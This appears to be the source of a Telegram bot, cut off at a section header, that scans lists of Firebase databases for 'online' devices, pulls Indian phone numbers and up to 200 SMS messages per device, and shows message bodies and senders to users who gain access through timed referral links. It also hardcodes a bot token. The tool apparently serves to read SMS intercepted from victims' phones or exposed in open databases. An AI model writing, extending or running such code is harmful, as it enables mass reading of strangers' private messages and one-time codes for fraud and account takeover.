"""
Firebase Device Monitor Bot v5
================================
Phone extraction ported directly from msh_1.py:
  - 9 _PHONE_PATTERNS (all variants)
  - _get_mob_nos() with full sim_info nesting
  - extract_phones_from_messages() with all patterns
  - 200-message deep fallback when first pass returns no phones
  - Two-pass message fetch (limitToLast=80 then 200)
Everything else: RAM-safe, disk-based, paginated, referral, auth users
"""

import os, re, json, time, asyncio, logging, traceback, hashlib, secrets
from typing import Any, Dict, List, Optional, Tuple

import aiohttp
from aiohttp import web as _web
from aiogram import Bot, Dispatcher, F, types
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiogram.filters import CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton

# ── CONFIG ────────────────────────────────────────────────────────────────────
BOT_TOKEN = os.getenv("BOT_TOKEN", "9064462182:AAE5_8HDX-zKAN_Ne4snzmcZ5EF4AOF4aYk")
ADMIN_ID  = int(os.getenv("ADMIN_ID", "8693300983"))

_DATA_DIR    = "/data" if os.path.isdir("/data") else "."
_SCAN_DIR    = os.path.join(_DATA_DIR, "scans")
FB_LIST_FILE = os.path.join(_DATA_DIR, "fb_sources.json")
AUTH_FILE    = os.path.join(_DATA_DIR, "auth_users.json")
INDEX_FILE   = os.path.join(_DATA_DIR, "dev_index.json")
REFER_FILE   = os.path.join(_DATA_DIR, "refer_codes.json")

os.makedirs(_SCAN_DIR, exist_ok=True)

FB_TIMEOUT   = 10
FB_MAX_BYTES = 6 * 1024 * 1024
MSG_BYTES    = 4 * 1024 * 1024
MSG_LIMIT    = 100
MSG_DEEP     = 200   # fallback when first pass finds no phones
RETRY_MAX    = 1
CONCURRENCY  = 50
DEV_PAGE     = 5
MSG_PAGE     = 5
REFER_HOURS  = 1

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger(__name__)

bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp  = Dispatcher(storage=MemoryStorage())

# ── FSM ───────────────────────────────────────────────────────────────────────
class S(StatesGroup):
    WAIT_FB_URL  = State()
    WAIT_FB_TXT  = State()
    WAIT_AUTH_UN = State()

# ── DISK HELPERS ──────────────────────────────────────────────────────────────
def _jload(path, default):
    try:
        if os.path.exists(path):
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
    except Exception: pass
    return default

def _jsave(path, data):
    try:
        os.makedirs(os.path.dirname(os.path.abspath(path)), exist_ok=True)
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f)
        os.replace(tmp, path)
    except Exception as e:
        log.error(f"_jsave({path}): {e}")

def _fb_key(url): return hashlib.md5(url.encode()).hexdigest()[:16]
def _scan_path(url): return os.path.join(_SCAN_DIR, f"{_fb_key(url)}.json")
def _scan_load_one(url): return _jload(_scan_path(url), {"online":[],"total":0,"offline":0,"scanned_at":0})
def _scan_save_one(url, data): _jsave(_scan_path(url), data)
def _scan_delete_one(url):
    try: os.remove(_scan_path(url))
    except Exception: pass

# ── FIREBASE LIST ─────────────────────────────────────────────────────────────
def _fb_load(): return _jload(FB_LIST_FILE, [])
def _fb_save(d): _jsave(FB_LIST_FILE, d)

def _normalize(url):
    try:
        u = url.strip()
        if not u.startswith("http"): return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u: return None
        u = u.rstrip("/")
        while u.endswith(".json"): u = u[:-5].rstrip("/")
        return u
    except: return None

def _short(url):
    try: return url.split("://",1)[-1].split(".",1)[0][:22]
    except: return url[:22]

def _fb_add(url):
    norm = _normalize(url)
    if not norm: return "invalid"
    data = _fb_load()
    if any(x["url"]==norm for x in data): return "duplicate"
    data.append({"url":norm,"added_at":int(time.time())}); _fb_save(data); return "added"

def _fb_remove_idx(idx):
    data = _fb_load()
    if 0 <= idx < len(data):
        url = data[idx]["url"]; data.pop(idx); _fb_save(data); _scan_delete_one(url); return True
    return False

def _fb_remove_urls(urls):
    data = _fb_load(); before = len(data)
    removed = [x["url"] for x in data if x["url"] in urls]
    data = [x for x in data if x["url"] not in urls]; _fb_save(data)
    for u in removed: _scan_delete_one(u)
    return before - len(data)

def _fb_dedup():
    data = _fb_load(); seen = set(); cleaned = []
    for x in data:
        if x["url"] not in seen: seen.add(x["url"]); cleaned.append(x)
    removed = len(data)-len(cleaned); _fb_save(cleaned); return removed

# ── AUTH USERS ────────────────────────────────────────────────────────────────
def _auth_load(): return _jload(AUTH_FILE, [])
def _auth_save(d): _jsave(AUTH_FILE, d)

def _auth_add_manual(username):
    un = username.lstrip("@").lower()
    data = _auth_load()
    for x in data:
        if x.get("username")==un:
            x["expires_at"]=0; x["role"]="admin_grant"; _auth_save(data); return True
    data.append({"username":un,"uid":0,"expires_at":0,"role":"admin_grant","added_at":int(time.time())})
    _auth_save(data); return True

def _auth_add_refer(uid, username, hours):
    un = username.lstrip("@").lower() if username else ""
    data = _auth_load(); expires = int(time.time()) + hours*3600
    for x in data:
        if x.get("uid")==uid and uid!=0:
            if x.get("role")=="refer":
                x["expires_at"] = max(x.get("expires_at",0), expires)
                _auth_save(data); return True
            elif x.get("role")=="admin_grant":
                return True
    data.append({"username":un,"uid":uid,"expires_at":expires,"role":"refer","added_at":int(time.time())})
    _auth_save(data); return True

def _auth_remove_idx(idx):
    data = _auth_load()
    if 0 <= idx < len(data):
        un = data[idx].get("username","?"); data.pop(idx); _auth_save(data); return un
    return None

def _auth_cleanup():
    data = _auth_load(); now = int(time.time())
    cleaned = [x for x in data if x.get("expires_at",0)==0 or x.get("expires_at",0)>now]
    if len(cleaned)!=len(data): _auth_save(cleaned)

def _is_authorized(user: types.User):
    if user.id == ADMIN_ID: return True
    _auth_cleanup()
    data = _auth_load(); now = int(time.time())
    un = (user.username or "").lower()
    for x in data:
        if x.get("uid")==user.id or (un and x.get("username")==un):
            exp = x.get("expires_at",0)
            if exp==0 or exp>now: return True
    return False

def _is_admin(user: types.User): return user.id == ADMIN_ID

# ── REFERRAL ──────────────────────────────────────────────────────────────────
def _refer_load(): return _jload(REFER_FILE, {})
def _refer_save(d): _jsave(REFER_FILE, d)

def _refer_create():
    code = secrets.token_urlsafe(10)
    data = _refer_load()
    data[code] = {"created_at": int(time.time()), "uses": 0}
    _refer_save(data); return code

def _refer_use(code, uid, username):
    data = _refer_load()
    if code not in data: return False
    data[code]["uses"] += 1; _refer_save(data)
    _auth_add_refer(uid, username, REFER_HOURS); return True

def _refer_delete(code):
    data = _refer_load()
    if code in data: del data[code]; _refer_save(data); return True
    return False

def _refer_list():
    data = _refer_load()
    return [{"code":k, **v} for k,v in data.items()]

# ── INDEX ─────────────────────────────────────────────────────────────────────
def _index_load(): return _jload(INDEX_FILE, [])
def _index_save(d): _jsave(INDEX_FILE, d)
_dead_urls: List[str] = []

# ── HTTP ──────────────────────────────────────────────────────────────────────
async def _fb_get(session, url, *, max_bytes=FB_MAX_BYTES, retries=RETRY_MAX):
    attempt = 0
    while attempt <= retries:
        attempt += 1
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=FB_TIMEOUT)) as r:
                if r.status in (401,403): return None,"ACCESS_DENIED"
                if r.status==404: return None,"NOT_FOUND"
                if r.status>=400:
                    if attempt<=retries: await asyncio.sleep(1.5**attempt); continue
                    return None,f"HTTP_{r.status}"
                body=b""
                async for chunk in r.content.iter_chunked(8192):
                    body+=chunk
                    if len(body)>max_bytes: return None,"TOO_LARGE"
                text=body.decode("utf-8",errors="ignore").strip()
                if not text or text=="null": return None,"EMPTY"
                return json.loads(text),"OK"
        except asyncio.TimeoutError:
            if attempt<=retries: await asyncio.sleep(1.5**attempt); continue
            return None,"TIMEOUT"
        except Exception as e:
            if attempt<=retries: await asyncio.sleep(1.5**attempt); continue
            return None,f"ERR:{e}"
    return None,"RETRIES_EXHAUSTED"

def _ep(base, path="", query=""):
    base=base.rstrip("/"); p=path.strip().strip("/")
    url=f"{base}/.json" if not p else f"{base}/{p}/.json"
    if query: url+=f"?{query.lstrip('?')}"
    return url

# ── ONLINE DETECTION (from msh_1.py) ─────────────────────────────────────────
def _is_online(info):
    if not isinstance(info, dict): return False
    st = info.get("status")
    if st is True or st == 1: return True
    if isinstance(st, str) and st.strip().lower() in ("true","online","1","active","yes"): return True
    if info.get("active") is True or info.get("isOnline") is True or info.get("online") is True: return True
    return False

# ── PHONE PATTERNS (all 9 from msh_1.py) ─────────────────────────────────────
_PHONE_PATTERNS = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'\b(?:phone|mobile|number|no\.?|num)[\s:\-]*([6-9]\d{9})\b', re.IGNORECASE),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
    re.compile(r'(?:Jio|JIO|Airtel|AIRTEL|Vi|VI|Vodafone|BSNL|JioFiber|SIM)\s+(?:Number|No\.?|Num)?\s*[:\-]?\s*([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(?:your\s+)?(?:mobile|mob\.?|phone|contact|calling|whatsapp)\s+(?:no\.?|number|num)?\s*[:\-]\s*(?:\+?91[-\s]?)([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(?:Number|No\.?|Mob|Phone)\s*[:\-]\s*([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
    re.compile(r'(?:\b91)([6-9][0-9]{9})\b'),
    re.compile(r'(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)'),
]

# ── _get_mob_nos (from msh_1.py — full sim_info nesting) ─────────────────────
def _get_mob_nos(info: dict) -> List[str]:
    phones = []
    if not isinstance(info, dict): return phones
    raw_fields = [
        info.get("mobNo"), info.get("mob_no"), info.get("mobile"),
        info.get("phoneNumber"), info.get("phone"), info.get("altPhone"),
        info.get("number"), info.get("contact"),
        info.get("mobile_number"), info.get("mobileNo"), info.get("mobileNumber"),
        info.get("msisdn"), info.get("sim1"), info.get("sim2"),
        info.get("sim1Number"), info.get("sim2Number"),
    ]
    for key in ("sim_info", "simInfo", "sims"):
        node = info.get(key)
        if isinstance(node, list):
            for item in node:
                if isinstance(item, dict):
                    for k in ("number","phone","mobile","msisdn"):
                        if item.get(k): raw_fields.append(item.get(k))
        elif isinstance(node, dict):
            for item in node.values():
                if isinstance(item, dict):
                    for k in ("number","phone","mobile","msisdn"):
                        if item.get(k): raw_fields.append(item.get(k))
    for raw in raw_fields:
        if raw:
            digits = re.sub(r"\D","",str(raw))
            if len(digits)==12 and digits.startswith("91"): digits=digits[2:]
            elif len(digits)==11 and digits.startswith("0"): digits=digits[1:]
            if len(digits)==10 and digits[0] in "6789":
                if digits not in phones: phones.append(digits)
    return phones

# ── extract_phones_from_messages (from msh_1.py — all 9 patterns) ────────────
def _extract_phones_from_messages(device_messages: Any) -> List[str]:
    found = []
    try:
        if not isinstance(device_messages, dict): return found
        for msg in device_messages.values():
            if not isinstance(msg, dict): continue
            text = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
            for pattern in _PHONE_PATTERNS:
                for number in pattern.findall(text):
                    digits = re.sub(r'[^0-9]','',number)
                    if len(digits)==10 and digits[0] in '6789':
                        if digits not in found: found.append(digits)
                    elif len(digits)==12 and digits.startswith('91') and digits[2] in '6789':
                        clean = digits[2:]
                        if clean not in found: found.append(clean)
    except Exception: pass
    return found

# ── SCAN ONE FIREBASE ─────────────────────────────────────────────────────────
async def scan_firebase(fb_url: str) -> Dict:
    session = aiohttp.ClientSession()
    try:
        # Root scan
        root_data, root_status = await _fb_get(session, _ep(fb_url), max_bytes=FB_MAX_BYTES)
        clients_data   = None
        messages_node  = {}

        if root_status=="OK" and isinstance(root_data, dict):
            clients_node = root_data.get("clients")
            if not isinstance(clients_node, dict):
                clients_node = root_data.get("devices")
            if isinstance(clients_node, dict):
                clients_data = clients_node
            mn = root_data.get("messages")
            messages_node = mn if isinstance(mn, dict) else {}

        if clients_data is None:
            c_data, c_st = await _fb_get(session, _ep(fb_url,"clients"), max_bytes=MSG_BYTES)
            if c_st=="OK" and isinstance(c_data, dict):
                clients_data = c_data
            else:
                return {"online":[],"total":0,"offline":0,"scanned_at":int(time.time())}

        if not clients_data:
            return {"online":[],"total":0,"offline":0,"scanned_at":int(time.time())}

        total      = len(clients_data)
        online_raw = [(cid,info) for cid,info in clients_data.items()
                      if isinstance(info,dict) and _is_online(info)]
        offline    = total - len(online_raw)

        async def _process(cid: str, info: dict):
            # Pass 1: phones from device info node
            phones = _get_mob_nos(info)

            # Pass 2: messages from root cache
            m_data = messages_node.get(cid) if messages_node else None
            if not isinstance(m_data, dict):
                q = f'orderBy="$key"&limitToLast={MSG_LIMIT}'
                fetched, st = await _fb_get(session, _ep(fb_url, f"messages/{cid}", q),
                                            max_bytes=MSG_BYTES, retries=1)
                if st=="OK" and isinstance(fetched, dict):
                    m_data = fetched

            if isinstance(m_data, dict) and m_data:
                for p in _extract_phones_from_messages(m_data):
                    if p not in phones: phones.append(p)

            # Pass 3: deep fallback — 200 messages (from msh_1.py v2)
            if not phones:
                q2 = f'orderBy="$key"&limitToLast={MSG_DEEP}'
                fetched2, st2 = await _fb_get(session, _ep(fb_url, f"messages/{cid}", q2),
                                              max_bytes=MSG_BYTES, retries=1)
                if st2=="OK" and isinstance(fetched2, dict) and fetched2:
                    for p in _extract_phones_from_messages(fetched2):
                        if p not in phones: phones.append(p)

            if not phones:
                log.warning(f"[NO-PHONE] {fb_url} cid={cid}")

            return cid, {"cid": cid, "phones": phones}

        sem = asyncio.Semaphore(CONCURRENCY)
        async def _bounded(cid, info):
            async with sem: return await _process(cid, info)

        results = await asyncio.gather(
            *[asyncio.create_task(_bounded(c,i)) for c,i in online_raw],
            return_exceptions=True
        )

        online_list = []
        for r in results:
            if isinstance(r, Exception): continue
            cid, payload = r
            online_list.append(payload)

        result = {"online": online_list, "total": total, "offline": offline,
                  "scanned_at": int(time.time()), "fb_url": fb_url}
        _scan_save_one(fb_url, result)
        return result

    except Exception as e:
        log.error(f"scan_firebase({fb_url}): {e}")
        return {"online":[],"total":0,"offline":0,"scanned_at":int(time.time())}
    finally:
        await session.close()

async def run_full_scan(fbs):
    global _dead_urls; _dead_urls = []
    sem = asyncio.Semaphore(CONCURRENCY)
    async def _one(fb):
        async with sem: return fb["url"], await scan_firebase(fb["url"])
    results = await asyncio.gather(*[asyncio.create_task(_one(fb)) for fb in fbs],
                                   return_exceptions=True)
    index = []
    for r in results:
        if isinstance(r, Exception): continue
        fb_url, res = r
        if not res.get("online"): _dead_urls.append(fb_url)
        for entry in res.get("online",[]):
            if entry.get("phones"):  # only index devices that have at least 1 phone
                index.append({"fb_url": fb_url, "cid": entry["cid"], "phones": entry["phones"]})
    _index_save(index)
    log.info(f"Scan: {len(index)} devices with phones, {len(_dead_urls)} dead FBs")

# ── MESSAGES ON-DEMAND ────────────────────────────────────────────────────────
async def fetch_messages(fb_url: str, cid: str) -> Dict:
    session = aiohttp.ClientSession()
    try:
        q = f'orderBy="$key"&limitToLast={MSG_LIMIT}'
        data, st = await _fb_get(session, _ep(fb_url, f"messages/{cid}", q),
                                  max_bytes=MSG_BYTES, retries=1)
        if st=="OK" and isinstance(data, dict): return data
        return {}
    except Exception: return {}
    finally: await session.close()

_msg_cache: Dict = {"key":"","msgs":{}}

# ── UI HELPERS ────────────────────────────────────────────────────────────────
BAR = "━━━━━━━━━━━━━━━━━━━━━━"

def _btn(text, cb): return InlineKeyboardButton(text=text, callback_data=cb)

def kb_home_admin():
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Online Devices","online:0"),  _btn("🔥 Firebases","fb_list")],
        [_btn("➕ Add Firebase","fb_add"),      _btn("📄 Bulk Add","fb_bulk")],
        [_btn("🗑 Remove Dead","fb_dead"),      _btn("🔁 Remove Dupes","fb_dedup")],
        [_btn("👥 Auth Users","auth_list"),     _btn("✅ Check","check")],
        [_btn("🔗 Referral Links","refer_list"),_btn("📤 Pull Firebases","pull_fb")],
    ])

def kb_home_user():
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Online Devices","online:0")],
    ])

def kb_home(user): return kb_home_admin() if _is_admin(user) else kb_home_user()
def kb_back(): return InlineKeyboardMarkup(inline_keyboard=[[_btn("🏠 Home","home")]])

def kb_online(index, page):
    total = len(index); total_pages = max(1,(total+DEV_PAGE-1)//DEV_PAGE)
    start = page*DEV_PAGE; chunk = index[start:start+DEV_PAGE]
    rows = []
    for i_local, entry in enumerate(chunk):
        idx    = start+i_local
        phones = entry.get("phones",[])
        ph_str = f"+91{phones[0]}" if phones else "—"
        rows.append([_btn(f"📱 {ph_str}", f"dev_view:{idx}")])
    nav = []
    if page>0:             nav.append(_btn("⬅️ Prev",f"online:{page-1}"))
    nav.append(_btn(f"{page+1}/{total_pages}","noop"))
    if page<total_pages-1: nav.append(_btn("Next ➡️",f"online:{page+1}"))
    rows.append(nav)
    rows.append([_btn("🔄 Refresh","do_scan"), _btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_device_numbers(dev_idx, phones):
    rows = []
    for i, ph in enumerate(phones):
        rows.append([_btn(f"📞 +91{ph} — View Messages", f"ph_msgs:{dev_idx}:{i}:0")])
    if not phones:
        rows.append([_btn("💬 View All Messages", f"msg_view:{dev_idx}:0")])
    rows.append([_btn("🔙 Online Devices","online:0"), _btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_msg_pages(back_base, page, total_pages):
    nav = []
    if page>0:             nav.append(_btn("⬅️ Prev",f"{back_base}:{page-1}"))
    nav.append(_btn(f"{page+1}/{total_pages}","noop"))
    if page<total_pages-1: nav.append(_btn("Next ➡️",f"{back_base}:{page+1}"))
    rows = [nav] if nav else []
    rows.append([_btn("🔙 Back","online:0"), _btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_fb_list(data):
    rows = []
    for i,fb in enumerate(data):
        rows.append([_btn(f"🔥 {_short(fb['url'])}",f"fb_detail:{i}"), _btn("❌",f"fb_rm:{i}")])
    rows.append([_btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_fb_detail(idx):
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Scan Now",f"fb_scan:{idx}"), _btn("❌ Remove",f"fb_rm:{idx}")],
        [_btn("🔙 Back","fb_list"), _btn("🏠 Home","home")],
    ])

def kb_auth_list(data):
    rows = []
    for i,u in enumerate(data):
        exp = u.get("expires_at",0)
        label = f"@{u.get('username','?')} ({'perm' if exp==0 else time.strftime('%H:%M',time.localtime(exp))})"
        rows.append([_btn(label,"noop"), _btn("❌",f"auth_rm:{i}")])
    rows.append([_btn("➕ Add User","auth_add"), _btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_refer_list(codes):
    rows = []
    for rc in codes:
        rows.append([_btn(f"🔗 ...{rc['code'][-8:]} (used:{rc['uses']})","noop"),
                     _btn("❌",f"refer_del:{rc['code']}")])
    rows.append([_btn("➕ New Link","refer_new"), _btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

# ── GUARDS ────────────────────────────────────────────────────────────────────
async def _deny(c): await c.answer("⛔ Access denied.", show_alert=True)
async def _deny_msg(m): await m.answer("⛔ Access denied.")

# ── /start ────────────────────────────────────────────────────────────────────
@dp.message(CommandStart())
async def h_start(m: types.Message, state: FSMContext):
    await state.clear()
    args = m.text.split(maxsplit=1)[1] if len(m.text.split())>1 else ""
    if args.startswith("ref_"):
        code = args[4:]
        if _is_authorized(m.from_user):
            await m.answer("✅ You already have access.", reply_markup=kb_home(m.from_user)); return
        un = m.from_user.username or ""
        if _refer_use(code, m.from_user.id, un):
            await m.answer(
                f"✅ Access granted for <b>{REFER_HOURS}h</b>!\nTap Online Devices to begin.",
                reply_markup=kb_home_user())
        else:
            await m.answer("❌ Invalid or expired referral link.")
        return
    if not _is_authorized(m.from_user):
        await m.answer("⛔ Access denied. Get a referral link from admin."); return
    await m.answer(f"<b>🔥 Firebase Device Monitor</b>\n<code>{BAR}</code>",
                   reply_markup=kb_home(m.from_user))

@dp.callback_query(F.data=="home")
async def cb_home(c: types.CallbackQuery, state: FSMContext):
    if not _is_authorized(c.from_user): await _deny(c); return
    await state.clear(); await c.answer()
    await c.message.edit_text(f"<b>🔥 Firebase Device Monitor</b>\n<code>{BAR}</code>",
                              reply_markup=kb_home(c.from_user))

@dp.callback_query(F.data=="noop")
async def cb_noop(c: types.CallbackQuery): await c.answer()

# ── CHECK ─────────────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="check")
async def cb_check(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    fbs = _fb_load(); index = _index_load()
    total_on = len(index); total_to = total_of = 0; last_ts = 0
    for fb in fbs:
        s = _scan_load_one(fb["url"])
        total_to += s.get("total",0); total_of += s.get("offline",0)
        if s.get("scanned_at",0)>last_ts: last_ts = s["scanned_at"]
    last_str = time.strftime("%d/%m %H:%M",time.localtime(last_ts)) if last_ts else "never"
    await c.message.edit_text(
        f"<b>✅ Check</b>\n<code>{BAR}</code>\n"
        f"🔥 Firebase sources: <b>{len(fbs)}</b>\n"
        f"📱 Total devices: <b>{total_to}</b>\n"
        f"🟢 Online (with phone): <b>{total_on}</b>\n"
        f"🔴 Offline: <b>{total_of}</b>\n"
        f"🕐 Last scan: <b>{last_str}</b>\n"
        f"👥 Auth users: <b>{len(_auth_load())}</b>",
        reply_markup=kb_home_admin(),
    )

# ── PULL FIREBASES ────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="pull_fb")
async def cb_pull_fb(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    fbs = _fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources saved.", reply_markup=kb_home_admin()); return
    content = "\n".join(fb["url"] for fb in fbs).encode("utf-8")
    fname = f"firebase_urls_{time.strftime('%Y%m%d_%H%M')}.txt"
    await c.message.answer_document(
        types.BufferedInputFile(content, filename=fname),
        caption=f"📤 <b>{len(fbs)}</b> Firebase URLs"
    )

# ── ONLINE DEVICES ────────────────────────────────────────────────────────────
@dp.callback_query(F.data.startswith("online:"))
async def cb_online(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    page = int(c.data.split(":")[1]); fbs = _fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources added yet.", reply_markup=kb_home(c.from_user)); return
    index = _index_load()
    if not index:
        await c.message.edit_text(
            "⏳ No scan data yet. Tap Refresh to scan.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn("🔄 Scan Now","do_scan"), _btn("🏠 Home","home")]
            ])
        ); return
    total = len(index)
    await c.message.edit_text(
        f"<b>📡 Online Devices — {total} active</b>\n<code>{BAR}</code>\nTap a number to view messages.",
        reply_markup=kb_online(index, page),
    )

@dp.callback_query(F.data=="do_scan")
async def cb_do_scan(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    fbs = _fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources.", reply_markup=kb_home(c.from_user)); return
    await c.message.edit_text(f"⏳ Scanning <b>{len(fbs)}</b> Firebase source(s)…")
    await run_full_scan(fbs)
    index = _index_load(); total = len(index)
    await c.message.edit_text(
        f"<b>📡 Online Devices — {total} active</b>\n<code>{BAR}</code>\nTap a number to view messages.",
        reply_markup=kb_online(index, 0),
    )

# ── DEVICE DETAIL ─────────────────────────────────────────────────────────────
@dp.callback_query(F.data.startswith("dev_view:"))
async def cb_dev_view(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    dev_idx = int(c.data.split(":")[1]); index = _index_load()
    if dev_idx >= len(index):
        await c.message.edit_text("⚠️ Index expired. Refresh Online Devices.", reply_markup=kb_home(c.from_user)); return
    entry  = index[dev_idx]; phones = entry.get("phones",[])
    if not phones:
        lines = ["<b>📱 Device</b>", f"<code>{BAR}</code>", "<i>No phone numbers found.</i>"]
    else:
        lines = ["<b>📱 Phone Numbers</b>", f"<code>{BAR}</code>",
                 "Tap a number to view its messages:", ""]
        for ph in phones:
            lines.append(f"  📞 <code>+91 {ph[:5]} {ph[5:]}</code>")
    await c.message.edit_text("\n".join(lines), reply_markup=kb_device_numbers(dev_idx, phones))

# ── MESSAGES BY PHONE ─────────────────────────────────────────────────────────
# ph_msgs:<dev_idx>:<ph_idx>:<page>
@dp.callback_query(F.data.startswith("ph_msgs:"))
async def cb_ph_msgs(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    parts   = c.data.split(":"); dev_idx=int(parts[1]); ph_idx=int(parts[2]); page=int(parts[3])
    index   = _index_load()
    if dev_idx >= len(index):
        await c.message.edit_text("⚠️ Index expired.", reply_markup=kb_home(c.from_user)); return
    entry   = index[dev_idx]; phones=entry.get("phones",[]); fb_url=entry["fb_url"]; cid=entry["cid"]
    target  = phones[ph_idx] if ph_idx<len(phones) else None
    cache_key = f"{fb_url}:{cid}"
    if _msg_cache["key"] != cache_key:
        await c.message.edit_text("⏳ Fetching messages…")
        msgs = await fetch_messages(fb_url, cid)
        _msg_cache["key"] = cache_key; _msg_cache["msgs"] = msgs
    else:
        msgs = _msg_cache["msgs"]

    # Filter by phone if possible
    if target:
        filtered = {k:v for k,v in msgs.items() if isinstance(v,dict) and any(
            target in str(v.get(f,"")) for f in ("sender","from","address","body","message","number")
        )} if msgs else {}
        if not filtered: filtered = msgs
    else:
        filtered = msgs

    ph_label = f"+91{target}" if target else "All"
    sorted_msgs = sorted(filtered.items(), key=lambda x:x[0], reverse=True)
    total_pages = max(1,(len(sorted_msgs)+MSG_PAGE-1)//MSG_PAGE)
    page        = max(0,min(page,total_pages-1))
    chunk       = sorted_msgs[page*MSG_PAGE:(page+1)*MSG_PAGE]
    back_base   = f"ph_msgs:{dev_idx}:{ph_idx}"

    lines = [f"<b>💬 Messages — {ph_label}</b>", f"<code>{BAR}</code>",
             f"<b>Page {page+1}/{total_pages}</b>  ({len(sorted_msgs)} msgs)", ""]
    if not sorted_msgs: lines.append("<i>No messages found.</i>")
    for mid, md in chunk:
        if isinstance(md, dict):
            body   = str(md.get("body") or md.get("message") or md.get("text") or "—")
            sender = str(md.get("sender") or md.get("from") or md.get("address") or "?")
            ts_raw = md.get("timestamp") or md.get("time") or mid
            try:    ts = time.strftime("%d/%m %H:%M",time.localtime(int(str(ts_raw)[:10])))
            except: ts = str(ts_raw)[:16]
        else:
            body = str(md); sender = "?"; ts = mid[:16]
        body = body[:300]+("…" if len(body)>300 else "")
        lines.append(f"<b>[{sender}]</b>  <i>{ts}</i>\n<code>{body}</code>\n")

    nav = []
    if page>0:             nav.append(_btn("⬅️ Prev",f"{back_base}:{page-1}"))
    nav.append(_btn(f"{page+1}/{total_pages}","noop"))
    if page<total_pages-1: nav.append(_btn("Next ➡️",f"{back_base}:{page+1}"))
    rows = [nav] if nav else []
    rows.append([_btn("🔙 Device",f"dev_view:{dev_idx}"), _btn("🏠 Home","home")])
    await c.message.edit_text("\n".join(lines),
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=rows))

@dp.callback_query(F.data.startswith("msg_view:"))
async def cb_msg_view(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    parts   = c.data.split(":"); dev_idx=int(parts[1]); page=int(parts[2])
    index   = _index_load()
    if dev_idx >= len(index):
        await c.message.edit_text("⚠️ Index expired.", reply_markup=kb_home(c.from_user)); return
    entry   = index[dev_idx]; fb_url=entry["fb_url"]; cid=entry["cid"]
    cache_key = f"{fb_url}:{cid}"
    if _msg_cache["key"] != cache_key:
        await c.message.edit_text("⏳ Fetching messages…")
        msgs = await fetch_messages(fb_url, cid)
        _msg_cache["key"] = cache_key; _msg_cache["msgs"] = msgs
    else:
        msgs = _msg_cache["msgs"]
    sorted_msgs = sorted(msgs.items(), key=lambda x:x[0], reverse=True)
    total_pages = max(1,(len(sorted_msgs)+MSG_PAGE-1)//MSG_PAGE)
    page        = max(0,min(page,total_pages-1))
    chunk       = sorted_msgs[page*MSG_PAGE:(page+1)*MSG_PAGE]
    back_base   = f"msg_view:{dev_idx}"
    lines = [f"<b>💬 All Messages</b>", f"<code>{BAR}</code>",
             f"<b>Page {page+1}/{total_pages}</b>  ({len(sorted_msgs)} total)", ""]
    if not sorted_msgs: lines.append("<i>No messages.</i>")
    for mid, md in chunk:
        if isinstance(md, dict):
            body   = str(md.get("body") or md.get("message") or md.get("text") or "—")
            sender = str(md.get("sender") or md.get("from") or "?")
            ts_raw = md.get("timestamp") or md.get("time") or mid
            try:    ts = time.strftime("%d/%m %H:%M",time.localtime(int(str(ts_raw)[:10])))
            except: ts = str(ts_raw)[:16]
        else: body=str(md); sender="?"; ts=mid[:16]
        body = body[:300]+("…" if len(body)>300 else "")
        lines.append(f"<b>[{sender}]</b>  <i>{ts}</i>\n<code>{body}</code>\n")
    nav = []
    if page>0:             nav.append(_btn("⬅️ Prev",f"{back_base}:{page-1}"))
    nav.append(_btn(f"{page+1}/{total_pages}","noop"))
    if page<total_pages-1: nav.append(_btn("Next ➡️",f"{back_base}:{page+1}"))
    rows = [nav] if nav else []
    rows.append([_btn("🔙 Device",f"dev_view:{dev_idx}"), _btn("🏠 Home","home")])
    await c.message.edit_text("\n".join(lines),
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=rows))

# ── FIREBASE LIST ─────────────────────────────────────────────────────────────
